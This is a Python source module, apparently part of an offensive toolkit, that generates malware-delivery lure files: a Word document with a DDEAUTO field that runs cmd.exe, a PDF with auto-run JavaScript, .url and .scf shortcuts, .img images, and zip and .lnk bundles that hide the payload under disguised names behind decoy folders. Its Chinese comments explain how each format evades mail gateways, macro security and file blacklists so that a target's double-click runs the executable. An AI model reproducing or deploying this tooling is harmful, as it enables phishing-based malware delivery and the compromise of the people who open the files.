# -*- coding: utf-8 -*-
"""docm / pdf / url / scf / img / zip / lnk 生成器（自 delivery.py 拆出）。"""
import base64
import os
import random
import shutil
import struct
import time
import zipfile

from .. import lnk as _lnk
from .iso import _gen_iso
from .common import (_ICO_CACHE, _tag, _safe_display, _write, _b64wrap, _SECTOR, _both16, _both32, _rec_time, _dir_rec, _pt_rec, _mangle, _joliet, _collect, _layout, _dir_children, _iso_dir_size, _joliet_dir_size, _pad, _pvd)

# --------------------------------------------------------------- OOXML DDE --
_CT = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
<Default Extension="xml" ContentType="application/xml"/>
<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
<Override PartName="/word/settings.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.settings+xml"/>
</Types>"""

_RELS = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
</Relationships>"""

_DOC_RELS = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/settings" Target="settings.xml"/>
</Relationships>"""

_SETTINGS = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
<w:updateFields w:val="true"/>
<w:zoom w:percent="100"/>
</w:settings>"""

_DOC_BODY = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
<w:body>
<w:p><w:pPr><w:jc w:val="center"/></w:pPr>
<w:r><w:rPr><w:b/><w:sz w:val="36"/></w:rPr><w:t>%TITLE%</w:t></w:r></w:p>
<w:p/>
<w:p><w:r><w:t>本文档由安全网关自动生成，正在同步内容，请稍候……</w:t></w:r></w:p>
<w:p/>
<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r>
<w:r><w:instrText xml:space="preserve"> DDEAUTO %CMD% </w:instrText></w:r>
<w:r><w:fldChar w:fldCharType="separate"/></w:r>
<w:r><w:t>正在同步…</w:t></w:r>
<w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>
<w:sectPr><w:pgSz w:w="11906" w:h="16838"/></w:sectPr>
</w:body>
</w:document>"""


def _gen_docm(exe_path, out_dir, display, **kw):
    """Word + DDE 字段。

    为什么不用宏
        .docm 里的 vbaProject.bin 需要 Office 或 oletools 才能生成，而且
        现代 Office 默认禁用宏并弹黄色警告条。DDE 走的是「域代码自动更新」，
        不受宏安全策略管辖，只需用户点一次「是」确认更新链接。
        成功率取决于 Office 版本与「受信任位置」策略，属于广撒网形态。
    """
    cmd = kw.get("cmd") or ('c:\\\\windows\\\\system32\\\\cmd.exe '
                            '"/k start "" "%s""' % exe_path.replace("\\", "\\\\"))
    doc = (_DOC_BODY.replace("%TITLE%", display)
                   .replace("%CMD%", cmd))
    dst = os.path.join(out_dir, display + ".docm")
    os.makedirs(out_dir, exist_ok=True)
    with zipfile.ZipFile(dst, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("[Content_Types].xml", _CT)
        zf.writestr("_rels/.rels", _RELS)
        zf.writestr("word/_rels/document.xml.rels", _DOC_RELS)
        zf.writestr("word/document.xml", doc)
        zf.writestr("word/settings.xml", _SETTINGS)
    return {"artifact": dst, "trigger": "Word 打开 → 提示更新链接 → 点是"}


def _gen_pdf(exe_path, out_dir, display, **kw):
    """最小 PDF + /OpenAction JavaScript。

    JS 里用 this.exportDataObject 或 app.launchURL 拉起本地文件。
    新版 Acrobat / 浏览器内置阅读器基本都会拦，属于「老环境兜底」形态。
    """
    target = exe_path.replace("\\", "/")
    js = ("app.launchURL('file:///%s', true);" % target)
    objects = []
    objects.append("<< /Type /Catalog /Pages 2 0 R "
                   "<< /OpenAction 5 0 R >> >>")
    objects.append("<< /Type /Pages /Kids [3 0 R] /Count 1 >>")
    objects.append("<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] "
                   "/Contents 4 0 R /Resources << /Font << /F1 6 0 R >> >> >>")
    stream = ("BT /F1 22 Tf 72 760 Td (%s) Tj ET" % display).encode("latin-1", "replace")
    objects.append("<< /Length %d >>\nstream\n" % len(stream)
                   + stream.decode("latin-1") + "\nendstream")
    objects.append("<< /Type /Action /S /JavaScript /JS (%s) >>" % js)
    objects.append("<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>")

    out = bytearray(b"%PDF-1.5\n%\xe2\xe3\xcf\xd3\n")
    offsets = [0]
    for i, body in enumerate(objects, 1):
        offsets.append(len(out))
        out += ("%d 0 obj\n%s\nendobj\n" % (i, body)).encode("latin-1", "replace")
    xref = len(out)
    n = len(objects) + 1
    out += ("xref\n0 %d\n" % n).encode()
    out += b"0000000000 65535 f \n"
    for off in offsets[1:]:
        out += ("%010d 00000 n \n" % off).encode()
    out += ("trailer\n<< /Size %d /Root 1 0 R >>\nstartxref\n%d\n%%%%EOF\n"
            % (n, xref)).encode()
    dst = os.path.join(out_dir, display + ".pdf")
    _write(dst, bytes(out))
    return {"artifact": dst, "trigger": "PDF 阅读器打开 → 触发 OpenAction"}


def _gen_url(exe_path, out_dir, display, **kw):
    """Internet 快捷方式：指向 UNC 或本地绝对路径。

    典型用法：把 exe 放到共享盘 / 已控主机的可写目录，.url 体积只有
    几十字节，几乎不被附件网关拦截，点开即从远端拉起。
    """
    target = kw.get("unc") or exe_path
    if not target.startswith("\\\\") and "://" not in target:
        target = "file:///" + target.replace("\\", "/").lstrip("/")
    body = "[InternetShortcut]\r\nURL=%s\r\nIconIndex=0\r\n" % target
    dst = os.path.join(out_dir, display + ".url")
    _write(dst, body)
    return {"artifact": dst, "trigger": "双击 → 从 %s 拉起" % target[:60]}


def _gen_scf(exe_path, out_dir, display, **kw):
    """Shell Command File：资源管理器直接按 [Shell] Command 执行。"""
    body = ("[Shell]\r\n"
            "Command=2\r\n"
            "IconFile=%s,0\r\n"
            "IconIndex=0\r\n"
            "\r\n"
            "[Taskbar]\r\n"
            "Command=%s\r\n"
            "Param= \r\n" % (exe_path, exe_path))
    dst = os.path.join(out_dir, display + ".scf")
    _write(dst, body)
    return {"artifact": dst, "trigger": "双击（Explorer 直接执行）"}


def _gen_img(exe_path, out_dir, display, **kw):
    """磁盘镜像：内容与 iso 完全一致，只换扩展名。

    为什么值得单独做一个 kind
        很多邮件网关 / 文件服务器只把 .iso 列进黑名单，.img 直接放行；
        而 Windows 10 起 .img 同样是「双击挂载成盘符」，行为完全等价。
        零成本多一条投递通道。
    """
    kw = dict(kw)
    kw["_ext"] = ".img"
    res = _gen_iso(exe_path, out_dir, display, **kw)
    res["trigger"] = "双击挂载（.img 同样由资源管理器原生挂载）→ 打开根目录的 lnk"
    return res


def _gen_zip(exe_path, out_dir, display, **kw):
    """压缩包：根目录 lnk + 隐藏载荷 + 诱饵目录。

    为什么还要 zip
        iso 只有 Win10/11 能双击挂载，Win7/8 需要装虚拟光驱；zip 是
        全平台原生支持，且「收到一个压缩包」比「收到一个光盘镜像」
        更符合日常办公语义。解压后用户看到的是一个文件夹 + 一个
        快捷方式，双击即中。
    """
    with open(exe_path, "rb") as fh:
        blob = fh.read()

    tag = _tag(6)
    cache_dir = "._c" + tag
    real_name = "s_%s.exe" % tag
    decoy = kw.get("decoy") or "资料"
    display_in = display

    lnk_blob = _lnk.build_lnk(
        "%s\\%s" % (cache_dir, real_name),
        description=display_in,
    )
    readme = ("压缩包内容已整理，请双击「%s」查看。\r\n" % display_in).encode("gbk")

    dst = os.path.join(out_dir, display + ".zip")
    os.makedirs(out_dir, exist_ok=True)
    with zipfile.ZipFile(dst, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(display_in + ".lnk", lnk_blob)
        zf.writestr("%s\\%s" % (cache_dir, real_name), blob)
        zf.writestr("%s\\说明.txt" % decoy, readme)
        bait = kw.get("bait")
        if bait and os.path.isfile(bait):
            try:
                with open(bait, "rb") as fh:
                    zf.writestr("%s\\%s" % (decoy, os.path.basename(bait)),
                                fh.read())
            except Exception:
                pass
    return {"artifact": dst,
            "trigger": "解压 → 双击根目录的「%s.lnk」" % display_in}


def _gen_lnk(exe_path, out_dir, display, **kw):
    """快捷方式 + 同目录载荷。

    .lnk 是单文件、几十字节、不带 MOTW，几乎所有附件网关都放行。
    但它本身不装载荷，必须有一个目标。这里把载荷复制成同目录下的
    伪装名（.dat），lnk 用相对路径指向它：操作员把两个文件放同一个
    文件夹发给目标，双击 lnk 即起。

    相对路径是关键：绝对路径会把「服务器上的临时目录」写死进去，
    到目标机上必然失效。
    """
    tag = _tag(6)
    companion = "Cache%s.dat" % tag
    shutil.copy2(exe_path, os.path.join(out_dir, companion))

    lnk_blob = _lnk.build_lnk(companion, description=display)
    dst = os.path.join(out_dir, display + ".lnk")
    _write(dst, lnk_blob)
    return {"artifact": dst,
            "trigger": "与 %s 放同一目录后双击（缺一不可）" % companion,
            "companions": [{"name": companion,
                            "size": os.path.getsize(os.path.join(out_dir, companion))}]}
